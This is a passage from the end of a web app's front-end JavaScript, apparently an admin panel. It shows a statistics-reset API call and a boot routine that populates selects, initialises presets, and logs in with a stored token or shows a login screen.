  await run(() => api('/api/stats/reset', { method: 'POST', body: {} }), 'Statistics reset');
});

/* ------------------------------------------------------------------ boot */

populateCategorySelects();
initPresets();
if (state.token) tryLogin(state.token).then((ok) => { if (!ok) showLogin(); });
else showLogin();
